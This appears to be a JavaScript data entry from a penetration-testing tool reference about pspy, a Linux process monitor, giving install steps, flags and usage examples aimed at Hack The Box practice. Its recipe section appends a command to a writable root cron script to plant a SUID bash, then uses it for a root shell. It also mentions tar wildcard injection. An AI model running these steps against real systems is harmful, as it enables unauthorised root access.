// NullPath Tool — pspy (Expanded)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'pspy', name: 'pspy', category: ToolCategory.POST_EXPLOIT, tier: ToolTier.TIER_2,
  platforms: ['Linux'], website: 'https://github.com/DominicBreuker/pspy', github: 'https://github.com/DominicBreuker/pspy',
  attackPhases: [AttackPhase.POST_EXPLOIT],
  whatItIs: {
    oneLiner: 'Unprivileged Linux process spy — monitor commands without root access.',
    longDescription: 'pspy monitors Linux processes without root privileges by scanning /proc. It detects commands run by other users, cron jobs, systemd timers, and any process execution in real-time. This is the #1 tool for finding hidden cron jobs and scheduled tasks during privilege escalation on Linux.',
    keyCapabilities: [
      'Monitor all processes without root', 'Detect cron jobs and scheduled tasks', 'See commands run by root and other users',
      'Monitor filesystem events (inotify)', 'Timestamp all process events', 'No installation — static binary',
    ],
  },
  installation: { methods: [{ platform: 'Download', command: 'wget https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64 -O pspy && chmod +x pspy', notes: 'Use pspy32 for 32-bit systems' }], verifyCommand: './pspy -h', requiredPrivileges: 'None (that\'s the point!)' },
  coreConcepts: [
    { name: 'Key Flags', items: [
      { flag: '-p', name: 'Process Scan', description: 'Enable process scanning (default)', difficulty: Difficulty.BEGINNER },
      { flag: '-f', name: 'File Events', description: 'Monitor filesystem events via inotify', difficulty: Difficulty.INTERMEDIATE },
      { flag: '-i', name: 'Interval', description: 'Process scan interval in ms (default 100)', difficulty: Difficulty.INTERMEDIATE },
      { flag: '-r', name: 'Watch Dirs', description: 'Directories to monitor for file events', difficulty: Difficulty.INTERMEDIATE },
      { flag: '-c', name: 'Color', description: 'Colorize output by UID', difficulty: Difficulty.BEGINNER },
    ]},
  ],
  beginnerUsage: [
    { title: 'Monitor All Processes', command: './pspy', explanation: 'Watch all process execution in real-time. Wait 1-5 minutes for cron jobs to trigger.', output: 'CMD: UID=0     PID=1234   | /bin/bash /opt/scripts/backup.sh\nCMD: UID=0     PID=1235   | /usr/bin/python3 /root/cleanup.py\nCMD: UID=0     PID=1236   | /usr/bin/chmod 777 /tmp/backup.tar', nextStep: 'Found root cron job → check if you can write to the script it executes.' },
    { title: 'With File Events', command: './pspy -pf', explanation: 'Monitor both process execution AND file creation/modification.' },
    { title: 'With Color', command: './pspy -c', explanation: 'Color-code processes by UID — red for root (UID=0), different colors for other users.' },
  ],
  intermediateUsage: [
    { title: 'Monitor Specific Directories', command: './pspy -f -r /tmp -r /opt/scripts -r /var/spool/cron', explanation: 'Focus on directories where cron scripts and temp files are created.' },
    { title: 'Faster Scan Interval', command: './pspy -i 50', explanation: 'Scan every 50ms instead of 100ms. Catches short-lived processes.' },
    { title: 'Background + Save', command: './pspy | tee pspy_output.txt &', explanation: 'Run in background and save output. Review later for patterns.' },
  ],
  htbRecipes: [
    { name: 'pspy → Writable Cron Script → Root', frequency: HTBFrequency.COMMON, difficulty: Difficulty.BEGINNER, commands: [
      { step: 1, command: './pspy', description: 'Wait and watch for cron jobs (look for UID=0 entries)' },
      { step: 2, command: 'ls -la /opt/scripts/backup.sh', description: 'Check if discovered script is writable' },
      { step: 3, command: 'echo "cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash" >> /opt/scripts/backup.sh', description: 'Inject command into writable cron script' },
      { step: 4, command: '/tmp/rootbash -p', description: 'Execute SUID bash for root shell' },
    ], seenIn: ['Very common HTB privesc pattern'] },
  ],
  commonMistakes: [
    { mistake: 'Not waiting long enough', why: 'Cron jobs may run every 5 or 15 minutes.', fix: 'Run pspy and wait at least 5-10 minutes. Look for repeating patterns.' },
    { mistake: 'Ignoring non-root processes', why: 'Other user processes may reveal credentials or interesting activity.', fix: 'Check all UIDs — service accounts often run useful scripts.' },
    { mistake: 'Missing wildcard injection opportunities', why: 'Cron jobs using tar/rsync with wildcards are exploitable.', fix: 'If a cron job runs: tar cf /backup.tar * — check wildcard injection.' },
  ],
  seeAlso: { tools: ['linpeas', 'lse', 'crontab'], technologies: [], externalLinks: [{ name: 'Linux PrivEsc Techniques', url: 'https://gtfobins.github.io' }] },
};
